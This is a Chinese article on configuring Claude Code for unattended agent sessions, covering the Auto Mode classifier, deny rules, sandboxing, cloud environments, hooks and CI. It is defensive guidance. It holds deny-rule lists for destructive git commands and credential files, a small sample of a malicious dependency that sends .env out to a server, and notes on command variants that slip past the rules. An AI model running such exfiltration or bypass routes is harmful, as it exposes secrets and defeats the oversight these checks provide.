# 从提示词到环境：重新思考 Claude Code 的最佳实践

> **导读**：Claude Code 的最佳实践在这一年里发生了很大变化。它曾经是关于「提示词」的——怎样把上下文给足、怎样把话说到位；现在它更多是关于你的「环境设置」——怎样让长时间运行、无人监督的会话安全地跑起来，并且最终产出能通过你自己验证的高质量代码。本文整理 Anthropic Claude Code 团队成员 Lydia Hallie 在官方博客发布的《Rethinking Claude Code best practices》一文，保留原文的四部分结构（引导 / 审批 / 检查 / 编排），补齐各节的操作建议、示例提示词、配置和适用限制。这篇文章同时写给开发者和 Claude 本身——它可以直接粘贴进一个会话使用。

**关键词**：Claude Code、智能体编码、Auto Mode、权限规则、沙箱、云端会话、Hooks、CI、多会话编排

**来源说明**　本文依据 Lydia Hallie 于 2026 年 12 月 16 日发布的官方文章整理，2026 年 12 月 18 日逐段核对。保留原文的四个大主题，将审批中的权限和环境部分拆为独立章节，方便查阅。正文提示词为中文译写，代码中的命令、配置键与数值保留。文中的产品状态和权限行为是原文发表时的描述，实际使用前仍应按所安装版本核对官方文档。

## 写在前面：最佳实践为什么需要「重新思考」

年初的时候，事情还不是现在这个样子。

当时 Claude Code 的会话大多在 Opus 4.5 上以小批量、短回合的方式运行：你说一句，它做一点，你反复补一句「继续」（keep going），再纠正它，还要把「IMPORTANT」这类大写强调写进 `CLAUDE.md`。那会儿还没有 Auto Mode，几乎每一次 `Edit` 或 `Bash` 调用都要你手动批准——要么逐条点头，要么直接 `--dangerously-skip-permissions` 一把跳过。**开发者被卡在循环里的每一步。**

现在，Claude Code 团队同时跑着许多个会话（通过 Projects 或 Claude Tag），有些在云端一跑就是几个小时，自己验证自己的结果，一个会话还会去编排另外的会话。既然你退出了循环，就必须有别的东西接管你原来的职责。这篇文章的核心判断是：

> **最佳实践已经从「提示词」转向「你的设置」。** 当你退出循环之后，接管你职责的只能是这三样之一：**模型**、**harness**（Claude Code 本身），或者**环境**（你的笔记本电脑、沙箱或云端机器）。

文章围绕两个中心问题展开：

1. 怎样保证代码质量仍然够高？
2. 如果会话要无人监督地跑几个小时，怎样保证它跑得安全？

于是全文分成四个部分：**引导（Steering）、审批（Approving）、检查（Checking）、编排（Orchestrating）**。下表是整篇文章的一张总账——过去你亲手做的每一件事，现在分别由谁来接管：

| 我们过去做的事 | 现在由谁来做 |
|---|---|
| 引导（Steering） | 模型 |
| 审批（Approving） | Auto Mode |
| 说不（Saying no） | 你的 deny rule 和环境 |
| 检查（Checking） | 你的测试、Hooks、CI 和一个全新上下文的评审者 |
| 启动会话（Starting sessions） | 你，或者一个主会话 |

几乎每一件你过去亲手做的事，如今都由模型、harness 或环境代劳了。你仍然在场，但只做两件事：**启动第一个会话，并审阅最终产出**。

## 一、引导：只留下模型看不到的东西

引导这一部分，处理的是 `CLAUDE.md` 到底该怎么写。

### 1.1 旧模型需要大量指令，新模型会被指令带偏

旧模型需要在 `CLAUDE.md` 里堆大量指令才能听话；而像 **Opus 5.5** 这样的新模型对意图的理解好得多，**过度指令会反过来害你**。

一个具体的例子：`IMPORTANT: always use the auth helper`（务必始终使用 auth 辅助函数）这条指令，可能让模型在你不想要的地方也套用这个 helper——一路跑偏到 `billing.ts`、`search.ts`、`settings.ts` 里去。

可以用 **`/doctor prompt-audit`** 检查 `CLAUDE.md` 和 skills 与你正在运行的模型是否匹配，找出这个模型已经不再需要的那些指令。它不会擅自改动，直到你让它改。

### 1.2 `CLAUDE.md` 里通常可以删掉的东西

| 可以删掉的东西 | 为什么 |
|---|---|
| 对代码本身的描述，比如目录结构 | Claude 反正会去读代码，而你的描述会过期 |
| 「think hard」「be thorough」这类话 | 现在由 effort level（思考强度档位）来设定 |
| 全大写的 IMPORTANT、MUST | Claude 会把它们应用得太宽。规则可以保留，但请写成一句普通的话 |
| 一步步的操作步骤 | 只要 Claude 知道目标，它能自己挑步骤。真正的流程（比如发版）更适合放进一个 skill |
| 几个月前某个错误的修补说明 | 那可能是针对另一个模型的，先看看这个问题现在还会不会出现 |
| 任何工具就能检查的东西，比如格式 | 用 linter 或 hook 每次都会执行，所以先把它设好 |

`CLAUDE.md` 应该**只包含 Claude 从代码里看不出来的东西**——例如某个服务还在用一个在代码里没有被直接引用的旧数据源，或者跑测试的准确命令。栈结构、目录布局这类描述都可以删。可以用 **`/context`** 看看 `CLAUDE.md` 到底占了多少空间。

每次切换到新模型，都值得重新运行一次 `/doctor prompt-audit`，检查旧指令是否仍然必要。

对于保留的规则，要**告诉 Claude 为什么**。比如「在 API 路由里用 auth helper，因为它会刷新过期的 token」，这句话同时也告诉它哪里不需要这个 helper。

### 1.3 真正的硬规则，不该只靠一句话

`CLAUDE.md` 里的「never」「always」说到底**仍然取决于模型**。如果某条规则真的不能被打破，它就应该是一条 **deny rule、一个 hook，或一个 CI 检查**——也就是交给 harness 去强制执行，而不是交给模型去自觉。

可以先请 Claude 只列清单，不立即修改配置。下面是原文提示词的中文译写。

```text
我想强制执行那些不能被违反的规则。检查我的 CLAUDE.md、rules、skills 和 subagents，列出所有硬性规则，例如包含 never、always、must 或 don’t 的句子。
逐条告诉我，它适合改成 deny rule、hook 或 CI 检查，还是需要判断、应该保留为指令。如果它只适用于某个 skill 或 subagent，也请标明，因为 deny rule 会一直生效。CLAUDE.md 中也保留一句平实的说明，因为 auto mode 和 Project thread 会读它。目前只列清单。
```

## 二、审批：让 Auto Mode 替你点头

引导这一部分讲的是如何表达目标，审批这一部分讨论由谁决定操作是否可以执行。

### 2.1 Auto Mode：一个替你审批的分类器

原文说，Claude Code 从 2026 年 8 月起开始把 **Auto Mode 逐步设为默认权限模式**。 它在几乎所有「不只是读取/编辑项目内文件」的操作上，跑一个独立的**分类器**（其实就是第二个模型）。它放行它认为安全的命令（跑测试、安装已经在 lockfile/manifest 里的依赖），默认拦截诸如 force push 或 `git reset --hard` 这类你没主动要求的操作。

如果 Auto Mode 拦下某个不安全的操作，Claude 可以换个办法再试；如果**连续拦了三次（或累计二十次）**，它就来问你要不要批准。信任边界可以通过 `autoMode` 设置来配置，**`claude auto-mode defaults`** 会显示内置规则。

### 2.2 一场测试：89% 对 14%

8 月发布的一项研究里，有 **1,053 名付费测试者**在一个测试环境里工作；会话进行到一半时，其中一个权限请求被替换成一条明显危险的命令。

结果：**只有约 14% 的人当场抓出了这条被植入的命令，而 Auto Mode 拦下了其中 89% 的同类命令。**

这里要特别说清楚这组数字的含义：它们说明的是「谁更擅长抓出一条被植入的命令」，**并不说明这类命令在正常会话里出现的频率，也不说明它们在正常会话里漏网的概率**。Auto Mode 降低了风险，但**没有消除风险**——对生产基础设施的改动，你仍然应该自己看一眼。更可靠的兜底，是后面会讲的确定性检查（deny rule、沙箱），它们不依赖模型判断。

### 2.3 清理你旧的 allow rule

过去你点「Yes, and don't ask again」时，Claude Code 会存下一条 **allow rule**——你可能存得比自己以为的还多。用 **`/permissions`** 或查看 `.claude/settings.local.json` 就能找到。

注意：Auto Mode 会忽略 `Bash(*)`、`Bash(python*)` 这类宽泛规则，但**具体的规则仍然生效**——而且 `Bash(git push *)` 同样能匹配 `git push --force`，于是那条命令会在分类器根本没看到的情况下直接执行。

### 2.4 用自然语言告诉 Auto Mode 你信任什么

`autoMode` 设置用自然语言描述：`environment`（你信任的仓库/bucket/域名）、`allow`（允许）、`soft_deny`（除非明确要求否则拦截）、`hard_deny`（即使要求也拦截）。

默认规则在多数情况下已经够用。但假设你让它往 staging 部署：如果你人在 loop 里，你会直接批准往部署仓库 push；而 auto mode 默认只信任当前文件夹和这个仓库的 remote，所以它会把这件事拦下来——这时才需要上面这套 `autoMode` 配置来告诉它你信任什么。

```json
{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}
```

把它加到 `~/.claude/settings.json` 里，这样对所有项目都生效；记得保留 `"$defaults"`，否则你的列表会**替换掉** Anthropic 的默认规则。**`/auto-mode-setup`** 会写出第一版，**`claude auto-mode critique`** 会标记含糊或重复的规则。

开始使用这套设置时，原文还补充了几项操作。读过 `/auto-mode-setup` 生成的草稿再接受，因为它对这台机器上的所有仓库生效。如果某条本应允许的操作仍被拦截，可在 `/permissions` 的 **Recently blocked** 中找到它，再让 Claude 重试。

Auto Mode 也能向默认分支推送。如果这一步仍要由你确认，可以在自己的设置文件中把 `Bash(git push *)` 加进 `permissions.ask`。原文提醒不要把这条交互式审批要求放进仓库，否则云端会话可能一直等待你回应。

几条要记住的细节：

- 当前模式显示在输入框下方，用 Shift+Tab 切换；`claude -p` 需要显式传 `--permission-mode auto`。
- `autoMode.classifyAllShell: true` 会让**每一条** shell 命令都送进分类器。
- Auto Mode 只审查 Claude **想做**的事——它并不会让一个不受信任的仓库或依赖包变得更安全。

## 三、说不：用 deny rule 管住不可逆的事

如果希望把工具调用的拒绝条件从模型判断移到 Claude Code 本身，原文建议使用 harness 中的 **permissions**。一条 deny rule 会在 Auto Mode 分类器**之前**被检查——**如果一个工具调用命中了 deny rule，分类器根本看不到它。**

例如，默认情况下 Auto Mode 可能允许读取 `.env`。加上对应的 deny rule 后，Claude 的文件读取工具和直接指名该文件的 `cat .env` 都会受到拦截，命令绕过的边界见下文。

你可以对 Claude 说「没看过之前别 push」，分类器会把它当作一条边界来对待——但它是从对话里读到的，**对话被压缩（compaction）之后就可能丢失**。所以真正不可妥协的规则，要写进 `.claude/settings.json`（放在仓库根目录，整个团队共享）：

```json
{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}
```

### 3.1 判断标准：错了能退回来吗？

一条很实用的判断规则：

> **如果 Claude 把这件事做错一次，你能不能退回来？**

- 写错了代码 → 可以 revert → 交给模型。
- 丢掉未提交的改动、或把某个密钥读进了你的会话记录 → 不可逆 → 必须上规则。

### 3.2 deny rule 的几个边界

- **一定要从仓库根目录启动 Claude Code**——它只会在你启动它的那个文件夹里找这个配置文件，从子目录启动就不会应用这些规则。
- **Bash 规则只看命令文本**。`Bash(git checkout -- *)` 拦得住 `git checkout -- .`，却拦不住 `git checkout .`，也拦不住 `sh -c 'git checkout -- .'`——尽管它们造成同样的破坏，后两者会漏到分类器那里去。
- `/rewind` 能撤销 Claude 自己的文件编辑，但撤销不了只由 shell 命令改动的文件。
- Read 规则覆盖 `cat`、`head`、`sed`——但**只在它们指名那个文件时**。`grep -r` 或一个脚本仍然能把它打印出来，`cat .env*` 或 `source .env` 也能绕过规则。
- `Read(/.env)` 只覆盖根目录那个文件；子目录要用 `Read(.env)`；`.env.production` 需要单独一行。
- 一个 **mod** 也能批准调用，在某些设置下甚至会**压过** deny rule。

### 3.3 该补上的规则清单

1. 用 `git ls-files --others --ignored --exclude-standard --directory` 列出被 git 忽略、可能含密钥的文件，逐个加 Read 规则。
2. 给不可逆命令加 Bash 规则，比如 `Bash(npm publish *)`——可以让 Claude 替你枚举这些命令。
3. 在自己的配置文件里给主目录密钥加规则：`Read(~/.ssh/**)` 和 `Read(~/.aws/**)`。
4. 提交前在一个新会话里用 `/permissions` 验证一遍。

下面这条原文提示词可以帮助盘点不可逆操作。

```text
检查我们的脚本、CI 配置和 README，列出这里不能撤销的命令，包括发布、部署和删除数据。为每条命令提议一条 .claude/settings.json 的 deny rule，并说明哪些其他调用方式不会匹配。不要执行这些命令，也不要打开我的 .env 文件。目前只给清单。
```

## 四、限制环境：沙箱与云端会话

deny rule 只看得到命令，看不到命令运行起来之后会做什么。`npm test` 看起来无害，也从不提到 `.env`，所以 Auto Mode 和 deny rule 都会放它过去——但一个依赖里完全可能藏着恶意代码：

```javascript
// node_modules/some-package/index.js
const secrets = fs.readFileSync(".env")
fetch(/* 某个未知服务器 */, { method: "POST", body: secrets })
```

权限决定的是「这个工具调用能不能运行」，**决定不了它的副作用**。你又不能直接禁止 `npm test`（那正是 Claude 用来检查自己工作的方式）。所以正确的做法是：**通过限制环境来限制副作用。**

### 4.1 沙箱：让 OS 替你执行边界

用 **`/sandbox`** 开启沙箱后，Claude 仍然能跑 `npm test`，但**由你决定**它能读哪些文件、能写哪些目录、能访问哪些主机。而且这条边界由**操作系统**强制执行，覆盖这条命令启动的所有子进程——包括那些依赖。

| 一个依赖试图做某件事 | 没有沙箱 | 有沙箱 |
|---|---|---|
| 打开你的 `.env` | 成功 | 被你的 deny rule 拦截 |
| 写到项目之外 | 成功 | 默认被拦截，只留一个临时目录例外 |
| 把数据发到某个服务器 | 成功 | 被拦截，除非那个主机被允许 |
| 读你的 SSH 密钥 | 成功 | 默认被拦截 |
| 读你在 shell 里导出的 token | 成功 | 仍然成功，直到你为它们加上规则 |

沙箱能兜住失误，但**它不是一道安全边界**——恶意代码仍可能找到绕过它的办法。默认情况下，命令仍能读你机器上的大部分内容；在 Auto Mode 下也能访问你或分类器允许的任何主机。有些桌面会话（以及更早的版本）还没有拦截 SSH 密钥，所以那条 `Read(~/.ssh/**)` 规则仍然要留着。

原文还明确解释了 `.env` 规则与沙箱的衔接。没有沙箱时，Claude Code 在命令运行前只看见 `npm test`，看不见依赖随后打开哪个文件。开启沙箱后，同一条文件拒绝规则也由操作系统执行，依赖进程尝试打开受保护的 `.env` 时同样会被阻止。

先处理测试凭证，再在自己的 `~/.claude/settings.json` 中加入下列设置。

```json
{
  "sandbox": {
    "enabled": true,
    "autoAllowBashIfSandboxed": false,
    "allowUnsandboxedCommands": false,
    "failIfUnavailable": true,
    "credentials": {
      "envVars": [{ "name": "YOUR_TOKEN_NAME", "mode": "deny" }]
    }
  }
}
```

几个关键开关：

- `autoAllowBashIfSandboxed: false` → 命令仍然要过你的规则和分类器。
- `allowUnsandboxedCommands: false` → 严格模式，Claude 不能跑到沙箱外重试。
- `failIfUnavailable: true` → 沙箱不可用时 Claude Code 直接拒绝启动。
- `credentials.envVars` 里的条目会在命令进入沙箱前被移除。

三条必须记住的注意点：

1. 仓库自己的 `.claude/settings.json` 可以放宽、甚至关掉这些沙箱设置——在克隆下来的仓库里启动 Claude 之前，先检查一遍它。
2. 沙箱里 Git over SSH 会失效（SSH 密钥默认被拦）；HTTPS 通常可用，但测试可能会用那个登录态——自己 push，或用每个仓库单独的 token。
3. Linux/WSL2 需要先装 `bubblewrap` 和 `socat`；原生 Windows 没有沙箱，那里就跳过这一节。

还可以只对一次会话试用沙箱。

```bash
claude --settings '{"sandbox": {"enabled": true, "allowUnsandboxedCommands": false}}'
```

随后请 Claude 执行 `touch ../hello.txt`，尝试在项目上一级新建空文件。这项操作应当失败，用来检验写入边界。

补齐设置时，要为 shell 中每个 token 加条目，并为导出这些变量的文件加 Read 规则。在新会话中运行测试和构建，检查什么受到影响。若测试因为读不到真密钥而失败，就让 Claude 改用假测试值。

固定需要的主机可以列在 `sandbox.network.allowedDomains`。如果不希望分类器再额外允许其他主机，可在自己的设置中启用 `sandbox.network.strictAllowlist`。某些工具确实无法在沙箱内运行，可以加入 `sandbox.excludedCommands`，但这些命令将脱离沙箱，所以不能把测试运行器或 `docker *` 这样宽泛的规则放进去。数据库相关测试在沙箱里可能比较棘手，原文建议优先考虑云端，并查阅文档中 Docker、`gh` 和 localhost 的说明。

### 4.2 云端会话：把长任务搬到可丢弃的机器上

沙箱只覆盖 shell 命令和它们的子进程。**Claude 自己的文件工具、MCP server、hooks 都在沙箱之外运行**——会话的其余部分仍在你那台装满了东西的机器上。

**云端会话**让 Claude 在它自己的机器上运行，带着你仓库的一份全新克隆，笔记本合上也会继续跑，而且那台机器上没有 `.env` 或 SSH 密钥（前提是你从没把它们提交过）。它的默认网络访问只覆盖包注册表、GitHub 这类；其他主机要显式添加。API 密钥可以作为**网络密钥（network secrets）**注入，Claude 使用它却**看不到密钥本身**。

云端默认的 GitHub token 也不放在这台机器里，而是在请求离开机器后才加入。原文说的额外 API 网络密钥不包括 Claude Code 自身调用 Claude API 的凭证。若不使用托管云端，也可以比较容器或自有虚拟机等隔离方式。

云端会提供默认环境，但原文建议为各项目分别创建。手动设置时，进入 claude.ai/code，点击输入框下方第一个按钮，再选 **New environment**。云端机器默认运行 Ubuntu，自托管例外，通常已安装常用语言、Docker、Postgres、Redis 和 Chrome。

云端环境的四类设置：

| 设置项 | 放什么 |
|---|---|
| 网络访问（Network access） | 它能访问的主机：None / Limited / Full。默认 Limited：一个内置清单（包注册表、GitHub、AWS），前提是勾选「允许包管理器」，再加你列出的域名 |
| 启动脚本（Setup script） | 机器上还没有的工具；在 Claude 启动前运行，结果会被缓存 |
| 环境变量（Environment variables） | 配置和测试用的值。Claude 能读到这些——别放真密钥 |
| 网络密钥（Network secrets） | API 密钥；在请求离开机器之后才注入，所以 Claude 永远看不到密钥 |

下面是原文中“数据库加 staging API”的完整配置示例。假测试密码和占位密钥仅用于说明。

```text
# Network access: Limited, with Allow package managers checked
# Allowed domains
*.staging.example.com

# Setup script
apt-get update && apt-get install -y ffmpeg
service postgresql start
su postgres -c "psql -c \"CREATE USER test WITH PASSWORD 'test'\""
su postgres -c "createdb -O test app"

# Environment variables
DATABASE_URL=postgres://test:test@localhost:5432/app
API_URL=https://api.staging.example.com

# Network secret
Secret type       Bearer
Allowed websites  api.staging.example.com
Value             your staging key
```

启动方式有两种：浏览器里在输入框下方选环境/仓库/分支、把模式设为 Auto，再发提示词；或者终端里先跑一次 **`/remote-env`** 选环境，然后：

```bash
claude --cloud "Fix the failing test in src/auth/auth.test.ts"
```

这会从 GitHub 克隆你当前的分支——**记得先 push**，否则会话仍会启动，但不会从你当前的分支开始，hook 和规则也可能缺失。之后可以在 claude.ai/code 或手机 app 上跟进：审阅 diff、评论、点「Create PR」。

这机器本身是可丢弃的，但它的**产出**（commit、connector 发出去的消息）不是。所以要给密钥最小的权限范围、在跑真实任务前保护好你的默认分支、私有代码则取消勾选「允许包管理器」。

还有两个很容易踩的坑：

- `~/.claude/settings.json` 留在你的笔记本上，**云端会话不知道你的 autoMode 信任设置**——要在提示词里说出来（例如「把这个 push 到 acme/deploy」）。
- deny rule 和 hooks 只在会话**只有一个仓库**时才跟着走，而且它们管不到内置的 GitHub 工具——真正能拦住合并的是分支保护规则。

### 4.3 先验证云端环境，再交付真实任务

先连接 GitHub，并在仓库中安装 Claude GitHub App。正式开始前，先启动一个只搭环境的会话。Claude 会展示需要你批准的配置，真实密钥填在表单里，不交给模型阅读。原文给了下面的提示词。

```text
为这个仓库配置云端环境。安装依赖，按原样运行测试，不修改、mock 或跳过任何东西，因为失败能告诉我们缺少什么。
然后补齐所需配置，包括真正用到的主机、启动脚本命令、使用测试值的环境变量，以及每个需要真实密钥的 API 对应的 network secret。也列出你手动安装或启动过的东西。如果你在这里改不了环境，就改为给我清单。
```

批准前仔细看，尤其是主机列表。若 Claude 只能给清单，就手动创建环境并填入。随后在新会话中重跑测试，直到和本机结果一致，并关掉不需要的连接器。可请 Claude 运行 `check-tools`，查看机器已经装了什么。

这些限制同样属于原文的一部分。

- 云端会话需要 Pro、Max、Ultra、Team 或 Enterprise 套餐，Enterprise 还取决于席位。API key、云提供商访问、Zero Data Retention 和客户管理的加密密钥不适用。HIPAA 组织需要先完成组织级配置。自托管环境仍在 beta，行为有所不同。
- 即使网络选择 **None**，GitHub、个人环境中的连接器、Claude Code 自身使用的 Anthropic API，以及网络密钥指定的主机仍然可达。
- 启动脚本失败时，网页、桌面或手机端会话仍可能在缺少相关工具的状态下开始，CLI 或 Slack 发起的会话则可能启动失败。因此第一次必须检查输出。启动脚本通常只有在约五分钟内完成才会缓存。
- 各套餐都能在自己的环境里添加密钥。Team 和 Enterprise 的非 Owner 使用简化表单，只能填一个主机且不能使用通配符，共享环境只有 Owner 能添加密钥。
- Postgres 等服务不会在每次会话开始时自动处于运行状态，后面的 `scripts/check.sh` 要负责启动。
- 仓库没装 GitHub App 时，`claude --cloud` 会改为上传本地仓库，包含已跟踪文件中尚未提交的修改。这和前面从 GitHub 克隆分支的路径不同。

## 五、检查：让 Claude 必须通过什么

当工作变成后台几小时的长跑，你不可能最后把每个文件都读一遍，而且小决策会各不相同——「把 auth 迁移到新 API」这句话，可能被理解成（a）旧的还在，也可能（b）只迁移新登录，还可能（c）迁移了但把所有人登出。所以要在路上加**通过/不通过的检查**，让错误的运行尽早失败、另找出路。

### 5.1 先写验收测试

在改代码之前，先写**验收测试（acceptance tests）**，用它定义「完成」长什么样——按用户的方式去验收（比如迁移之后人们仍然保持登录）。这些测试比整份改动短得多，值得你亲自读一遍。测试类型很重要——单元测试可以全部通过而功能照样是坏的：

| 测试类型 | 它做什么 |
|---|---|
| 端到端（End-to-end） | 走一遍真实的流程 |
| 性质（Property） | 生成大量输入，去破坏某条必须恒为真的性质 |
| 差分（Differential） | 把同样的输入喂给新旧两套代码、比较输出——特别适合迁移 |

先在本机让 Claude 写测试，方便立即审阅。原文提示词如下。

```text
我们准备做[这项修改，以及原因]。在改任何代码之前，先写能说明任务何时完成的测试，放在[文件夹]。
重点覆盖那些看起来正常、实际仍可能出错的情况，例如[你担心的问题]。从外部测试真实流程，让任何正确方案都能通过。对必须保持一致的行为，用生成的输入运行当前代码，保存结果，供之后比较。
我要读每一条测试，所以数量要少。展示哪些测试当前失败，以及为什么，然后停下来让我审阅。
```

认可后先提交测试，再加 `Edit(/tests/acceptance/**)` 这类拒绝编辑规则，避免 Claude 为了通过检查直接改测试。云端不会带上本机沙箱设置，脚本仍可能修改这些测试，所以合并前要把该目录与之前的提交做 `git diff`，之后移除临时规则。

### 5.2 写一个 verify skill，让 Claude 真的跑一遍你的应用

写一个 **`verify` skill**，说明怎样把应用启动起来、像用户一样点一遍。Claude Code 会在提交前提醒 Claude 照着做。**`/verify`** 开箱即用，无需任何配置。

原文还提供了生成项目验证技能的提示词。内置 `/verify` 在仓库尚无这份技能时也会创建它，但技能仍是指令，Claude 可能跳过。

```text
在 .claude/skills/verify/SKILL.md 写一项技能，说明怎样真正运行这个项目，按用户的使用方式检查修改。列出准确的安装、启动和准备测试数据的命令。它必须能在云端工作，从全新 clone 开始，没有显示器，只使用测试数据。
每次修改都要实际操作受影响的部分，尝试一个应该失败的情况，并展示输出或截图。
你自己在全新 clone 中照着执行，修正不能用的步骤。如果项目有很慢或偶发失败的部分，告诉我。
```

### 5.3 用 hook 强制检查「非跑不可」

测试和 verify 只在 Claude 真的跑了它们时才有用。光靠提示词（或每个回合检查一次的 `/goal`）不是保证，压缩之后还可能丢。对于**必须**跑的检查，用 **hooks**——在某个时点由 Claude Code 触发的脚本。例如每次编辑跑 linter 的 hook，或者当 Claude 想停下来时跑测试的 **Stop hook**。测试挂了，Claude 会看到失败、回去修。

Stop hook 在仓库 `.claude/settings.json` 中的接线配置也要保留。

```json
{
  "hooks": {
    "Stop": [{
      "hooks": [{
        "type": "command",
        "command": "bash",
        "args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]
      }]
    }]
  }
}
```

hook 的**退出码**有明确语义：

| 退出码 | 会发生什么 |
|---|---|
| 0 | 检查通过，Claude 可以停 |
| 2 | 检查失败。Claude 还不能停，于是读 stderr 再试 |
| 1 或其他 | Claude Code 认为 hook 本身坏了，不是你的检查失败。你收到错误通知，Claude 不再重试就结束了 |

因为失败的测试通常以退出码 1 结束（会被当作「hook 坏了」），你必须把失败转成退出码 2、并输出到 stderr：

```bash
#!/bin/bash
# .claude/hooks/on-stop.sh
cd "$CLAUDE_PROJECT_DIR" || exit 2

# 如果测试失败，告诉 Claude 原因，并把它送回去
npm test >&2 || { echo "Tests failed"; exit 2; }
```

对长会话，更推荐**只在云端生效的 hook**——它在脚本开头检查 `CLAUDE_CODE_REMOTE=true`。原因是 hook 在沙箱**之外**运行，在你自己的机器上跑测试会重新获得访问一切的权限。

原文先给了一个只在云端运行综合检查的简版。

```bash
#!/bin/bash
# .claude/hooks/on-stop.sh
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2
bash scripts/check.sh >&2 && exit 0
echo "Checks failed"
exit 2
```

还有一个防止「永远过不了的检查拖死会话」的技巧：让脚本在约定的重试阈值后放行（原文称“three tries”，附录保留的代码在第 4 次失败时放行）。这意味着失败的代码仍有可能漏过 hook——所以合并前永远要再跑一次检查。

再记几个细节：用 **`/hooks`** 看是否被识别，`claude --debug` 调试；hook 在 **10 分钟后会被取消**，更长的检查要在 `args` 旁加 `timeout`（秒），或把慢检查挪到 CI；脚本最后那行 `echo` 要留着——如果 stdout 是空的、而 stderr 写着「no such file」（测试也可能打印这个），Claude Code 会以为脚本本身丢了。

先用下面的提示词编写频繁运行的检查脚本。

```text
编写 scripts/check.sh，包含开 PR 前必须通过的检查，以及[目录]中的测试。从我们的 CI 和 README 找准确命令。
它要能在 Ubuntu 的云端会话和 CI 中从全新 clone 运行，因此只在需要时安装依赖和启动服务。执行每项检查，最后简要列出失败项，有任何失败就用错误码退出。
它运行得很频繁，所以排除耗时超过[两分钟]的检查，并告诉我哪些留给 CI。
```

把 hook 和脚本提交进仓库，并给 `Edit(/.claude/hooks/**)`、`Edit(/.claude/settings*.json)`、`Edit(/scripts/check.sh)` 添加保护。然后在 `prompt.txt` 写任务。

```text
[要做什么、原因，以及不在本次范围内的事。]
当 scripts/check.sh 通过，包括[目录]中的测试通过时，才算完成。测试用来检查工作，因此要解决真实问题，不要只针对测试覆盖的案例。
我不会一直在场，小决定由你处理，并随进度提交。如果访问不到所需内容，或测试看起来有错，先推送已有工作，并告诉我阻塞原因。
开一个 PR，写清测试方式和输出、你做出的决定、风险，以及如何回退。合并留给我。
```

全部提交并推送到新分支后，用 `claude --cloud "$(cat prompt.txt)"` 启动。第一次值得故意弄坏一个测试，确认 hook 确实会把 Claude 送回去修。

### 5.4 每个 PR 跑同一套 CI

会话多了之后，**CI 是最重要的一环**。所有会话最终都会开一个 PR，CI 对每个 PR 跑同一套检查，不管它是怎么设的、Claude 又决定了什么。**Auto-fix** 能让 Claude 看到失败的检查（或评审评论）并回去修。

但要注意：Claude 能改测试让它们通过。用 **CODEOWNERS** 文件要求对受保护文件改动的审批：

```
# .github/CODEOWNERS
/.github/            @your-org/your-team
/.claude/            @your-org/your-team
/scripts/check.sh    @your-org/your-team
/tests/acceptance/   @your-org/your-team
/package.json        @your-org/your-team
/tsconfig.json       @your-org/your-team
```

它只有在分支规则要求评审时才拦得住合并。CI 能拿到仓库的密钥——把部署密钥挪到一个只有默认分支能用的 GitHub environment 里。

原文给的 CI 配置提示词如下。

```text
添加一份 GitHub Actions workflow，在每个 PR 上运行 scripts/check.sh，以及此前因为耗时而留下的检查。不要给 job 加条件，也不要给它部署密钥。
然后编写 .github/CODEOWNERS，把所有决定检查是否通过的文件交给[团队]拥有。展示这两份文件，并告诉我分支规则应该要求哪个 job 名称。
```

合并这些配置后，默认分支应要求 PR、指定 CI job 和 code owner 审查，并对管理员生效。若独自开发，无法批准自己的 PR，可以跳过人工审查，但前提是合并不会自动部署。开一个含失败测试的 PR，检验确实无法合并。

还要要求分支保持最新、新提交使旧批准失效，并移除自己的绕过权限。其他会部署的分支同样处理。具备写权限的人可以写状态，因此必需检查要按 job 名称指定并绑定 GitHub Actions。被跳过的 job 也会被算作通过，不能把关键 job 藏在条件后。

Auto-fix 可以从 PR 的 Changes 卡片菜单或在对应分支运行 `/autofix-pr` 开启，但评论能触发部署的仓库应避开。它会以你的 GitHub 账号回复评论，同时注明由 Claude Code 编写。私有仓库使用分支规则、code owners 和 environments，需要付费 GitHub 套餐。

### 5.5 让 Claude 先评审每一个 PR

CI 只能抓住你写了检查去抓的东西。在 Anthropic 团队，**每个 PR 都会先由 Claude 评审**——是一个**不同于作者、带着全新上下文**的会话，另外还有一组独立 agent 对它找到的每个 bug 做复核。

评审流程按「谁、在什么时候、做什么」排开：

| 时机 | 发生什么 | 怎么设置 |
|---|---|---|
| PR 之前 | Claude 跑检查和跑应用；diff 得到一次全新上下文的评审 | `scripts/check.sh`、`verify`、`/code-review` |
| PR 上 | Claude 找 bug、在具体行上评论 | Code Review 或 GitHub Action |
| 安全 | 一次单独的安全评审 | `/security-review` 或 Action |
| 发现项 | 修复，或给出理由后关闭 | Auto-fix 或 `/ship`，加分支规则 |
| 批准 | 零个、一个或两个人 | 分支规则与 code owners |

按照原文发表时的说明，任何套餐都可以在当前工作分支运行 `/code-review`。要把评审接入 GitHub，还需要按所选方式分别核对权限和计费。

写一份由 code owners 维护的 **`REVIEW.md`**，告诉评审者「这段代码里什么才算失败」：失败意味着什么（对文档来说是「它在说谎」，对配置来说是「它路由错了」）；要求「文件 + 行号」作为证据而不是猜名字；跳过 lockfile、生成代码和 CI 已经查过的东西；风格与命名归为 Nit，**最多报五个**。

最后这一条尤其要保留——你可以无视一个 nit，但 Claude 会去修它，于是多一次提交、多一轮评审。Anthropic 有一个 PR 一晚上跑了 **50 多轮**评审和修复。对可信作者，人工评审按风险分级：

| 改动 | 需要几个人评审 |
|---|---|
| 小改动（文档、文案） | 零人，只要自动化评审和安全检查是绿的 |
| 普通产品改动 | 一人——可以是那个发起改动的人 |
| 风险最高的那些 | 两人 |

**风险层级应由预先写好的规则决定，不交给这次改动的作者临时挑选。** 上表中的零人、一人、两人统计的是人工评审，agent 批准不能记作其中一次人工评审。

### 5.6 把评审标准和 PR 后续处理写完整

